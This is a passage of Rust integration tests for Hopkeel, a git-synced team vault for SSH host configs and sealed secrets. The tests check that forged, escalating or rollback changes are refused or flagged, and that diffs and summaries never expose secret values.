        assert_eq!(marco.host("Web").hostname, "forge.example.com");
    }

    /// A forge pull-request merge (board A/B's card): an unsigned branch commit X and an unsigned
    /// merge U of main and X. U can't be endorsed while X is untrusted; once X is endorsed, U can
    /// be too, and the other member verifies both.
    pub fn endorse_forge_merge_after_its_branch(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(&w, "priya", &rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let main = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&main).unwrap();
        let rel = "hosts/prod/web.toml";
        let web = std::fs::read_to_string(root.join(rel))
            .unwrap()
            .replace("web.example.com", "forge.example.com");
        std::fs::write(root.join(rel), &web).unwrap();
        let x = s
            .commit(&[PathBuf::from(rel)], "branch edit", None)
            .unwrap();
        s.reset_to(&main).unwrap();
        let files = BTreeMap::from([(rel.to_string(), Some(web.into_bytes()))]);
        let u = s
            .commit_merge(&x, &files, "Merge pull request #1", None)
            .unwrap();
        assert_eq!(s.parents(&u).unwrap(), vec![main, x.clone()]);
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);

        let o = priya.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 2 },
            "{o:?}"
        );
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            Some(Reason::UntrustedParent)
        );
        let _ = endorse(&mut priya, &x);
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            None,
            "its branch commit is endorsed now"
        );
        let _ = endorse(&mut priya, &u);
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.pushed > 0);
        let o = marco.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.applied.contains(&x) && o.applied.contains(&u));
        assert_eq!(marco.host("Web").hostname, "forge.example.com");
    }

    /// A change holding a file too large for a vault never blanks the review: it is listed unread
    /// (`TooLarge`) and can't be endorsed, and while it is in the fetch no other change can be
    /// accepted either (no round gets past it).
    pub fn oversized_incoming_change_is_listed_unread(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, _marco) = team(&w, &rt);
        let before = outside_edit(&w, &rt);
        let big = vec![b'a'; hopkeel_core::store::MAX_FILE_BYTES + 1];
        let u = outside_files(&w, &rt, &[("snippets/big.toml", big)]);
        let _ = priya.sync();
        let too_large = Reason::TooLarge {
            path: "snippets/big.toml".into(),
        };
        assert_eq!(
            review::pending(&priya.vault, &priya.trust).unwrap(),
            vec![(u.clone(), too_large.clone())]
        );
        let diff = review::change_diff(priya.vault.store().unwrap(), &u).unwrap();
        assert_eq!(diff[0].file_diff, "file too large to show");
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            Some(too_large.clone())
        );
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &before, &*priya.dev.ks).unwrap(),
            Some(too_large)
        );
        let head = priya.head();
        let r = review::accept_change(
            &mut priya.vault,
            &mut priya.trust,
            &before,
            &*priya.dev.ks,
            &priya.conflicts,
        );
        assert!(matches!(r, Err(CoreError::Forbidden(_))), "{r:?}");
        assert!(priya.trust.accepted.is_empty());
        assert_eq!(priya.head(), head);
    }

    /// U stacked on P, which this device only accepted: the team doesn't trust P, so an endorse of
    /// U would vouch for nothing; refused until P is endorsed.
    pub fn endorse_refused_for_change_stacked_on_an_only_accepted_parent(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, _marco) = team(&w, &rt);
        let p = outside_edit(&w, &rt);
        let u = outside(&w, &rt, "hosts/prod/db.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("db.example.com", "db2.example.com")
                .into_bytes()
        });
        let _ = priya.sync();
        let _ = review::accept_change(
            &mut priya.vault,
            &mut priya.trust,
            &p,
            &*priya.dev.ks,
            &priya.conflicts,
        )
        .unwrap();
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            Some(Reason::UntrustedParent)
        );
        let r = review::endorse(
            &mut priya.vault,
            &mut priya.trust,
            &u,
            &*priya.dev.ks,
            &priya.conflicts,
        )
        .unwrap();
        assert_eq!(r, Endorsed::Refused(Reason::UntrustedParent));
        let _ = endorse(&mut priya, &p);
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            None,
            "P is endorsed now"
        );
    }

    /// Escalation: an outside change G grants Marco editor of snippets/; Priya accepts it and
    /// builds M on it; S edits a snippet on top. Marco accepts G (M then verifies for him), and his
    /// endorse of S is refused: the team doesn't trust G, so his grant there counts for nothing.
    pub fn endorse_after_accepting_a_grant_is_refused(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let me = marco.dev.ks.person();
        let g = outside(&w, &rt, ".hopkeel/access.toml", |t| {
            let mut a = String::from_utf8(t.unwrap()).unwrap();
            a.push_str(&format!(
                "\n[[grant]]\nperson = \"{me}\"\narea = \"snippets/\"\nlevel = \"editor\"\n"
            ));
            a.into_bytes()
        });
        let _ = priya.sync();
        let _ = review::accept_change(
            &mut priya.vault,
            &mut priya.trust,
            &g,
            &*priya.dev.ks,
            &priya.conflicts,
        )
        .unwrap();
        priya.edit("Db", |h| h.port = Some(2200));
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let m = priya.head();
        let s = outside_files(&w, &rt, &[("snippets/x.toml", b"body = \"ls\"\n".to_vec())]);
        let _ = marco.sync();
        let _ = review::accept_change(
            &mut marco.vault,
            &mut marco.trust,
            &g,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        assert_eq!(
            marco.trust.trusted_head.as_ref(),
            Some(&m),
            "M verifies for him now"
        );
        let r = review::endorse_check(&marco.vault, &marco.trust, &s, &*marco.dev.ks).unwrap();
        assert!(r.is_some(), "the endorse would rest on his accepted grant");
        let r = review::endorse(
            &mut marco.vault,
            &mut marco.trust,
            &s,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        assert!(matches!(r, Endorsed::Refused(_)), "{r:?}");
    }

    /// AccessChangedSince: U forks before Priya revokes Marco's prod/ access and is merged on the
    /// forge after it. Under U's own base Marco may write it; under the head he no longer may.
    pub fn endorse_refused_when_access_changed_since(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let t = priya.head();
        priya.vault.put_access(&[]).unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let r_head = priya.head();
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(&w, "priya", &rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        s.fast_forward(&r_head).unwrap();
        s.reset_to(&t).unwrap();
        let rel = "hosts/prod/web.toml";
        let web = std::fs::read_to_string(root.join(rel))
            .unwrap()
            .replace("web.example.com", "forge.example.com");
        std::fs::write(root.join(rel), &web).unwrap();
        let u = s
            .commit(&[PathBuf::from(rel)], "old branch edit", None)
            .unwrap();
        s.reset_to(&r_head).unwrap();
        let files = BTreeMap::from([(rel.to_string(), Some(web.into_bytes()))]);
        let merged = s
            .commit_merge(&u, &files, "Merge pull request #2", None)
            .unwrap();
        assert_eq!(r.push(&s, &merged, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        assert_eq!(marco.trust.trusted_head.as_ref(), Some(&r_head));
        let name = marco.dev.ks.device_name().to_owned();
        assert_eq!(
            review::endorse_check(&marco.vault, &marco.trust, &u, &*marco.dev.ks).unwrap(),
            Some(Reason::AccessChangedSince { person: name })
        );
    }

    /// Neither a sealed value nor its ciphertext appears in a diff: secret references read
    /// "sealed" / "changed" and a `secrets/*.age` file reads "sealed blob changed".
    pub fn diff_never_contains_secret_values(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let to = [
            priya.dev.ks.device_recipient(),
            priya.dev.ks.recovery_recipient(),
        ];
        let (s1, s2) = priya
            .vault
            .batch(
                |_| "add Vault".to_string(),
                |v| {
                    let (s1, _) = v.put_secret(SecretString::from("hunter2-pw"), &to)?;
                    let (s2, _) = v.put_secret(SecretString::from("other-pw"), &to)?;
                    let mut h = host("Vault");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s1),
                    });
                    v.put_host(&prod(), h)?;
                    Ok((s1, s2))
                },
            )
            .unwrap();
        let _ = priya.send();
        let _ = marco.sync();
        let st = priya.vault.store().unwrap();
        let head = priya.head();
        let blob2 = st
            .read_at(&head, &format!("secrets/{s2}.age"))
            .unwrap()
            .unwrap();
        let blob1 = st
            .read_at(&head, &format!("secrets/{s1}.age"))
            .unwrap()
            .unwrap();
        let host_toml =
            String::from_utf8(st.read_at(&head, "hosts/prod/vault.toml").unwrap().unwrap())
                .unwrap();
        // Outside: point the proxy at the other secret and swap the first blob's bytes.
        let u = outside_files(
            &w,
            &rt,
            &[
                (
                    "hosts/prod/vault.toml",
                    host_toml
                        .replace(&s1.to_string(), &s2.to_string())
                        .into_bytes(),
                ),
                (&format!("secrets/{s1}.age"), blob2.clone()),
            ],
        );
        let _ = marco.sync();
        let diff = review::change_diff(marco.vault.store().unwrap(), &u).unwrap();
        let text = format!("{diff:?}");
        for bad in ["hunter2-pw", "other-pw", "age-encryption"] {
            assert!(!text.contains(bad), "{bad} leaked: {text}");
        }
        for blob in [&blob1, &blob2] {
            let lossy = String::from_utf8_lossy(&blob[blob.len() - 32..]).into_owned();
            assert!(!text.contains(&lossy));
        }
        let sealed = diff.iter().find(|f| f.path.ends_with(".age")).unwrap();
        assert_eq!(sealed.file_diff, "sealed blob changed");
        assert!(sealed.rows.is_empty());
        let h = diff
            .iter()
            .find(|f| f.path == "hosts/prod/vault.toml")
            .unwrap();
        assert_eq!(h.change, FileChange::Changed);
        let pw = h.rows.iter().find(|r| r.field == "proxy.password").unwrap();
        assert_eq!(
            (pw.before.as_str(), pw.after.as_str(), pw.changed),
            ("sealed", "changed", true)
        );
        assert!(
            h.rows.iter().filter(|r| r.changed).count() == 1,
            "{:?}",
            h.rows
        );
    }

    /// A change touching `.hopkeel/`, identities or a host's address is flagged, field by field.
    pub fn policy_touching_change_is_security_relevant(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let st = marco.vault.store().unwrap();
        let head = marco.head();
        let access =
            String::from_utf8(st.read_at(&head, ".hopkeel/access.toml").unwrap().unwrap()).unwrap();
        let web =
            String::from_utf8(st.read_at(&head, "hosts/prod/web.toml").unwrap().unwrap()).unwrap();
        let u = outside_files(
            &w,
            &rt,
            &[
                (
                    ".hopkeel/access.toml",
                    access.replace("editor", "viewer").into_bytes(),
                ),
                (
                    "hosts/prod/web.toml",
                    web.replace("web.example.com", "evil.example.com")
                        .into_bytes(),
                ),
                ("identities/ops.toml", b"name = \"ops\"\n".to_vec()),
                ("snippets/x.toml", b"body = \"ls\"\n".to_vec()),
            ],
        );
        let _ = marco.sync();
        let st = marco.vault.store().unwrap();
        let sec = security_relevant(st, &u).unwrap();
        let paths: Vec<&str> = sec.iter().map(|(p, _)| p.as_str()).collect();
        assert_eq!(
            paths,
            vec![
                ".hopkeel/access.toml",
                "hosts/prod/web.toml",
                "identities/ops.toml"
            ]
        );
        let diff = review::change_diff(st, &u).unwrap();
        let f = |p: &str| diff.iter().find(|d| d.path == p).unwrap();
        assert!(f(".hopkeel/access.toml")
            .rows
            .iter()
            .filter(|r| r.changed)
            .all(|r| r.security));
        let web = f("hosts/prod/web.toml");
        let hn = web.rows.iter().find(|r| r.field == "hostname").unwrap();
        assert!(hn.security && hn.before == "web.example.com" && hn.after == "evil.example.com");
        assert!(f("snippets/x.toml").rows.iter().all(|r| !r.security));
        assert_eq!(f("snippets/x.toml").change, FileChange::Added);
    }

    fn staging() -> FolderPath {
        FolderPath::new(vec!["staging".into()]).unwrap()
    }

    fn name_of(p: &Peer) -> String {
        p.vault
            .policy()
            .member(p.dev.ks.person())
            .unwrap()
            .name
            .clone()
    }

    /// One group per change (§6.5): "Priya changed 3 hosts in prod/" with one item per host, ids
    /// shown by name, security flags from the review diff; an added host is one line, no items.
    pub fn summary_groups_by_change_and_counts_security(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya
            .vault
            .batch(
                |_| "setup".to_string(),
                |v| {
                    v.put_host(&prod(), host("Edge"))?;
                    let mut web = v
                        .hosts()
                        .map(|(_, h)| h)
                        .find(|h| h.label == "Web")
                        .cloned();
                    if let Some(web) = web.as_mut() {
                        web.port = Some(22);
                        v.put_host(&prod(), web.clone())?;
                    }
                    Ok(())
                },
            )
            .unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        let from = marco.head();
        let edge = priya.host("Edge");
        let (mut db, mut web, mut e) = (priya.host("Db"), priya.host("Web"), edge.clone());
        priya
            .vault
            .batch(
                |_| "three hosts".to_string(),
                |v| {
                    web.port = Some(2222);
                    db.jump = Some(vec![edge.id]);
                    e.tags = vec!["replica".into()];
                    v.put_host(&prod(), web)?;
                    v.put_host(&prod(), db)?;
                    v.put_host(&prod(), e)?;
                    Ok(())
                },
            )
            .unwrap();
        priya.vault.put_host(&staging(), host("Worker")).unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 2, "{o:?}");
        let _ = marco.sync();
        let st = marco.vault.store().unwrap();
        let groups = summarise(st, &marco.trust, Some(&from), &marco.head()).unwrap();
        let p = name_of(&priya);
        let texts: Vec<&str> = groups.iter().map(|g| g.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                format!("{p} changed 3 hosts in prod/"),
                format!("{p} added host staging/worker")
            ]
        );
        assert!(groups.iter().all(|g| g.who == p));
        let items: Vec<(&str, &str, bool)> = groups[0]
            .items
            .iter()
            .map(|i| (i.path.as_str(), i.text.as_str(), i.security))
            .collect();
        assert_eq!(
            items,
            vec![
                ("hosts/prod/db.toml", "jump through + Edge", true),
                ("hosts/prod/edge.toml", "tags + #replica", false),
                ("hosts/prod/web.toml", "port 22 → 2222", true),
            ]
        );
        assert_eq!(groups[0].items.iter().filter(|i| i.security).count(), 2);
        assert!(groups[1].items.is_empty(), "{:?}", groups[1]);
        let text = format!("{groups:?}");
        assert!(!text.contains(&edge.id.to_string()), "no raw id: {text}");
    }

    /// An unverified change is never summarised; once accepted on this device it is, and an outside
    /// change has no member to name.
    pub fn unverified_never_summarised(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let u = outside_edit(&w, &rt);
        let o = marco.sync();
        assert_eq!(o.unverified.len(), 1, "{o:?}");
        let st = marco.vault.store().unwrap();
        let tip = st.get_ref(INCOMING).unwrap().unwrap();
        assert_eq!(tip, u);
        let groups = summarise(st, &marco.trust, Some(&from), &tip).unwrap();
        assert!(groups.is_empty(), "{groups:?}");
        let _ = review::accept_change(
            &mut marco.vault,
            &mut marco.trust,
            &u,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        let st = marco.vault.store().unwrap();
        let groups = summarise(st, &marco.trust, Some(&from), &tip).unwrap();
        assert_eq!(groups.len(), 1, "{groups:?}");
        assert_eq!(groups[0].change, u);
        assert_eq!(groups[0].text, "Someone changed host prod/web");
        assert_eq!(
            groups[0].items[0].text,
            "address web.example.com → forge.example.com"
        );
    }

    /// No secret value, ciphertext or secret id in a summary: a repointed secret reference reads
    /// "proxy password changed", sealed blobs (by name or by header) only "secret changed", and a
    /// snippet body only its changed line count.
    pub fn summary_never_contains_secret_values(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let to = [
            priya.dev.ks.device_recipient(),
            priya.dev.ks.recovery_recipient(),
        ];
        let snip = hopkeel_core::model::Snippet {
            id: EntityId::new(),
            slug: String::new(),
            label: "rotate-logs".into(),
            body: "a\nb\nc\nd\n".into(),
        };
        let (s1, s2, s3) = priya
            .vault
            .batch(
                |_| "add Vault".to_string(),
                |v| {
                    let (s1, _) = v.put_secret(SecretString::from("hunter2-pw"), &to)?;
                    let (s2, _) = v.put_secret(SecretString::from("other-pw"), &to)?;
                    let (s3, _) = v.put_secret(SecretString::from("third-pw"), &to)?;
                    let mut h = host("Vault");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s1),
                    });
                    v.put_host(&prod(), h)?;
                    v.put_snippet(snip.clone())?;
                    Ok((s1, s2, s3))
                },
            )
            .unwrap();
        let _ = priya.send();
        let _ = marco.sync();
        let from = marco.head();
        let st = priya.vault.store().unwrap();
        let head = priya.head();
        let read = |p: &str| st.read_at(&head, p).unwrap().unwrap();
        let blob1 = read(&format!("secrets/{s1}.age"));
        let blob2 = read(&format!("secrets/{s2}.age"));
        let host_toml = String::from_utf8(read("hosts/prod/vault.toml")).unwrap();
        let snip_toml = String::from_utf8(read("snippets/rotate-logs.toml")).unwrap();
        let u = outside_files(
            &w,
            &rt,
            &[
                (
                    "hosts/prod/vault.toml",
                    host_toml
                        .replace(&s1.to_string(), &s2.to_string())
                        .into_bytes(),
                ),
                (&format!("secrets/{s1}.age"), blob2.clone()),
                // An unrelated secret re-sealed in the same change: still said.
                (&format!("secrets/{s3}.age"), blob1.clone()),
                ("hosts/prod/blob.toml", blob1.clone()),
                ("snippets/rotate-logs.toml", {
                    let mut t: toml::Table = snip_toml.parse().unwrap();
                    t.insert("body".into(), "x\ny\nz\nd\n".into());
                    toml::to_string(&t).unwrap().into_bytes()
                }),
            ],
        );
        let _ = marco.sync();
        let _ = review::accept_change(
            &mut marco.vault,
            &mut marco.trust,
            &u,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        let st = marco.vault.store().unwrap();
        let groups = summarise(st, &marco.trust, Some(&from), &u).unwrap();
        assert_eq!(groups.len(), 1, "{groups:?}");
        let text = format!("{groups:?}");
        for bad in ["hunter2-pw", "other-pw", "third-pw", "age-encryption"] {
            assert!(!text.contains(bad), "{bad} leaked: {text}");
        }
        for blob in [&blob1, &blob2] {
            let lossy = String::from_utf8_lossy(&blob[blob.len() - 32..]).into_owned();
            assert!(!text.contains(&lossy));
        }
        let item = |p: &str| {
            groups[0]
                .items
                .iter()
                .find(|i| i.path == p)
                .unwrap_or_else(|| panic!("no item {p}: {text}"))
                .text
                .clone()
        };
        assert_eq!(item("hosts/prod/vault.toml"), "proxy password changed");
        assert_eq!(item("hosts/prod/blob.toml"), "secret added");
        assert_eq!(item("snippets/rotate-logs.toml"), "body changed (3 lines)");
        // The secrets the host's changed reference names are said by the host's line; an
        // unrelated re-sealed one by its own.
        let sealed: Vec<(&str, &str)> = groups[0]
            .items
            .iter()
            .filter(|i| i.path.starts_with("secrets/"))
            .map(|i| (i.path.as_str(), i.text.as_str()))
            .collect();
        let s3_path = format!("secrets/{s3}.age");
        assert_eq!(sealed, vec![(s3_path.as_str(), "secret changed")], "{text}");
        let words: String = groups[0].items.iter().map(|i| i.text.as_str()).collect();
        for id in [&s1, &s2, &s3] {
            assert!(
                !words.contains(&id.to_string()),
                "no secret id in item text: {text}"
            );
            assert!(!groups[0].text.contains(&id.to_string()), "{text}");
        }
    }

    /// An accepted change whose manifest claims Priya but that she never signed (another key
    /// signed it) is never summarised as hers: only a change the verifier vouches for names anyone.
    pub fn forged_manifest_is_not_summarised_as_its_claimed_signer(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let mallory = dev("mallory-laptop");
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(&w, "priya", &rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        let rel = "hosts/prod/web.toml";
        let web = std::fs::read_to_string(root.join(rel))
            .unwrap()
            .replace("web.example.com", "forged.example.com");
        std::fs::write(root.join(rel), &web).unwrap();
        let m = Manifest {
            format: 1,
            kind: Kind::Change,
            vault: priya.vault.id(),
            person: priya.dev.ks.person(),
            device: priya.dev.ks.device(),
            time: 1,
            summary: "edit Web".into(),
            parents: vec![tip.0.clone()],
            files: vec![FileHash {
                path: rel.into(),
                sha256: Some(hex(web.as_bytes())),
            }],
            endorses: None,
        };
        let forged = Signed::sign(m, &*mallory.ks).unwrap();
        let u = s
            .commit(&[PathBuf::from(rel)], &embed("edit Web", &forged), None)
            .unwrap();
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);
        let o = marco.sync();
        assert_eq!(o.unverified.len(), 1, "{o:?}");
        let _ = review::accept_change(
            &mut marco.vault,
            &mut marco.trust,
            &u,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        let st = marco.vault.store().unwrap();
        let groups = summarise(st, &marco.trust, Some(&from), &u).unwrap();
        assert_eq!(groups.len(), 1, "{groups:?}");
        let p = name_of(&priya);
        assert_eq!(groups[0].who, "Someone", "{groups:?}");
        assert!(!groups[0].text.contains(&p), "{groups:?}");
    }

    /// A Hopkeel merge and an endorse on the trusted line verify in their own right, so their
    /// signer is named (verified_signer never disagrees with the walk on honest changes).
    pub fn verified_signer_names_merges_and_endorses(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.edit("Db", |h| h.port = Some(2201));
        marco.edit("Web", |h| h.port = Some(2202));
        let _ = priya.sync();
        let o = marco.sync();
        assert_eq!(o.pushed, 2, "his edit and his merge: {o:?}");
        let m = marco.head();
        let _ = priya.sync();
        let st = priya.vault.store().unwrap();
        assert_eq!(st.parents(&m).unwrap().len(), 2);
        let view = TeamView::new(st, &priya.trust);
        let who = view.signer(st, &m).unwrap();
        assert_eq!(who.map(|s| s.person), Ok(name_of(&marco)));
        let u = outside_edit(&w, &rt);
        let _ = priya.sync();
        let e = endorse(&mut priya, &u);
        let _ = priya.sync();
        let _ = marco.sync();
        let st = marco.vault.store().unwrap();
        assert_eq!(marco.trust.trusted_head.as_ref(), Some(&e));
        let view = TeamView::new(st, &marco.trust);
        let who = view.signer(st, &e).unwrap();
        assert_eq!(who.map(|s| s.person), Ok(name_of(&priya)));
        // The endorsed outside change itself names no one: nobody signed it.
        assert!(view.signer(st, &u).unwrap().is_err());
    }

    /// A commit on the remote's main writing `rel` as `f(old)`, whose manifest claims `person`'s
    /// `device` in `vault` and is signed by `by`.
    #[expect(
        clippy::too_many_arguments,
        reason = "a test helper naming every forged field"
    )]
    fn signed_outside(
        w: &Where,
        rt: &tokio::runtime::Handle,
        by: &KeyStore,
        person: EntityId,
        device: EntityId,
        vault: EntityId,
        rel: &str,
        f: impl FnOnce(String) -> String,
    ) -> ChangeId {
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(w, "priya", rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        let text = f(std::fs::read_to_string(root.join(rel)).unwrap());
        std::fs::write(root.join(rel), &text).unwrap();
        let m = Manifest {
            format: 1,
            kind: Kind::Change,
            vault,
            person,
            device,
            time: 1,
            summary: "edit".into(),
            parents: vec![tip.0.clone()],
            files: vec![FileHash {
                path: rel.into(),
                sha256: Some(hex(text.as_bytes())),
            }],
            endorses: None,
        };
        let signed = Signed::sign(m, by).unwrap();
        let u = s
            .commit(&[PathBuf::from(rel)], &embed("edit", &signed), None)
            .unwrap();
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);
        u
    }

    fn accept_here(p: &mut Peer, u: &ChangeId) {
        let _ =
            review::accept_change(&mut p.vault, &mut p.trust, u, &*p.dev.ks, &p.conflicts).unwrap();
    }

    fn nobody_named(groups: &[hopkeel_core::change::summary::Group], name: &str) {
        assert!(!groups.is_empty());
        for g in groups {
            assert_eq!(g.who, "Someone", "{groups:?}");
            assert!(!g.text.contains(name), "{groups:?}");
        }
    }

    fn waiting(p: &Peer) -> Vec<hopkeel_core::change::waiting::Waiting> {
        let st = GitStore::open(&p.root).unwrap();
        let set = hopkeel_core::change::waiting::waiting_hosts(&st, &p.trust).unwrap();
        assert!(!set.partial, "{set:?}");
        set.hosts
    }

    /// The host ids badged, and each one's texts.
    fn badged(p: &Peer) -> BTreeMap<String, Vec<String>> {
        let mut m: BTreeMap<String, Vec<String>> = BTreeMap::new();
        for w in waiting(p) {
            m.entry(w.host).or_default().push(w.text);
        }
        m
    }

    /// The badge set is Changes' pending set: only the host the waiting change touches, gone once
    /// this device accepts it, and gone on the device that endorsed it before that is pushed.
    pub fn badge_only_where_unverified_waits(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        assert!(waiting(&marco).is_empty(), "nothing waits");
        let u = outside_edit(&w, &rt);
        let _ = marco.sync();
        let _ = priya.sync();
        let web = marco.host("Web").id.to_string();
        let ws = waiting(&marco);
        assert_eq!(ws.len(), 1, "{ws:?}");
        assert_eq!(
            (
                ws[0].host.as_str(),
                &ws[0].change,
                &ws[0].reason,
                &ws[0].refused
            ),
            (
                web.as_str(),
                &Some(u.clone()),
                &Some(Reason::NoManifest),
                &None
            )
        );
        assert_eq!(ws[0].text, "address set to “forge.example.com”");
        // A newer change on top, accepted alone: it still waits on U (Changes lists it), but this
        // device has reviewed it, so only U badges.
        let u2 = outside(&w, &rt, "hosts/prod/db.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("db.example.com", "forge-db.example.com")
                .into_bytes()
        });
        let _ = marco.sync();
        let _ = priya.sync();
        accept(&mut marco.trust, &u2);
        assert!(review::pending(&marco.vault, &marco.trust)
            .unwrap()
            .iter()
            .any(|(c, _)| c == &u2));
        let ws = waiting(&marco);
        assert_eq!(ws.len(), 1, "{ws:?}");
        assert_eq!(ws[0].change, Some(u.clone()));
        accept_here(&mut marco, &u);
        assert!(waiting(&marco).is_empty(), "accepted for me: no badge");
        let _ = endorse(&mut priya, &u);
        let ws = waiting(&priya);
        assert!(
            ws.iter().all(|x| x.change.as_ref() != Some(&u)),
            "endorsed, not yet sent: no badge: {ws:?}"
        );
        assert_eq!(ws.len(), 1, "U2 still waits for Priya: {ws:?}");
        assert_eq!(priya.remote_tip(), Some(u2), "the endorse is not pushed");

        // An edit that leaves Web's file unparsable still badges Web (its id from the trusted
        // side), and an outside delete of Db badges Db.
        let g = outside(&w, &rt, "hosts/prod/web.toml", |_| b"not = [toml".to_vec());
        let d = {
            let dir = TempDir::new().unwrap();
            let root = dir.path().join("c");
            let r = remote(&w, "priya", &rt);
            let mut s = git_store(r.clone_into(&root).unwrap());
            let tip = s.get_ref(INCOMING).unwrap().unwrap();
            s.fast_forward(&tip).unwrap();
            std::fs::remove_file(root.join("hosts/prod/db.toml")).unwrap();
            let d = s
                .commit(&[PathBuf::from("hosts/prod/db.toml")], "web delete", None)
                .unwrap();
            assert_eq!(r.push(&s, &d, None).unwrap(), PushOutcome::Pushed);
            d
        };
        let _ = marco.sync();
        let db = marco.host("Db").id.to_string();
        let ws = waiting(&marco);
        let of = |c: &ChangeId| {
            ws.iter()
                .find(|x| x.change.as_ref() == Some(c))
                .map(|x| (x.host.clone(), x.text.clone()))
        };
        assert_eq!(
            of(&g),
            Some((web.clone(), "host changed".to_owned())),
            "{ws:?}"
        );
        assert_eq!(of(&d), Some((db, "host removed".to_owned())), "{ws:?}");
    }

    /// A scratch clone at the remote's main, for building commits by hand.
    fn scratch(
        w: &Where,
        rt: &tokio::runtime::Handle,
    ) -> (TempDir, PathBuf, GitStore, GitRemote, ChangeId) {
        let dir = TempDir::new().unwrap();
        let root = dir.path().join("c");
        let r = remote(w, "priya", rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        (dir, root, s, r, tip)
    }

    /// I-1, rollback: X forks from an older trusted change G that still has Web's old address,
    /// then M merges the trusted head H with X as its first parent and keeps X's Web. Neither
    /// change's first-parent diff shows Web, but the fetched Web differs from the trusted one.
    pub fn badge_survives_a_rollback_merge(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.edit("Web", |h| h.hostname = "new.example.com".into());
        let _ = priya.sync();
        let _ = marco.sync();
        let h = marco.head();
        let web = marco.host("Web").id.to_string();
        let g = marco.vault.store().unwrap().parents(&h).unwrap()[0].clone();
        assert!(String::from_utf8(
            marco
                .vault
                .store()
                .unwrap()
                .read_at(&g, "hosts/prod/web.toml")
                .unwrap()
                .unwrap()
        )
        .unwrap()
        .contains("web.example.com"));
        let (_d, root, mut s, r, tip) = scratch(&w, &rt);
        assert_eq!(tip, h);
        s.reset_to(&g).unwrap();
        std::fs::create_dir_all(root.join("snippets")).unwrap();
        std::fs::write(root.join("snippets/x.toml"), "body = \"x\"\n").unwrap();
        let x = s
            .commit(&[PathBuf::from("snippets/x.toml")], "side", None)
            .unwrap();
        let m = s.commit_merge(&h, &BTreeMap::new(), "merge", None).unwrap();
        assert_eq!(s.parents(&m).unwrap(), vec![x.clone(), h.clone()]);
        assert_eq!(r.push(&s, &m, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        let b = badged(&marco);
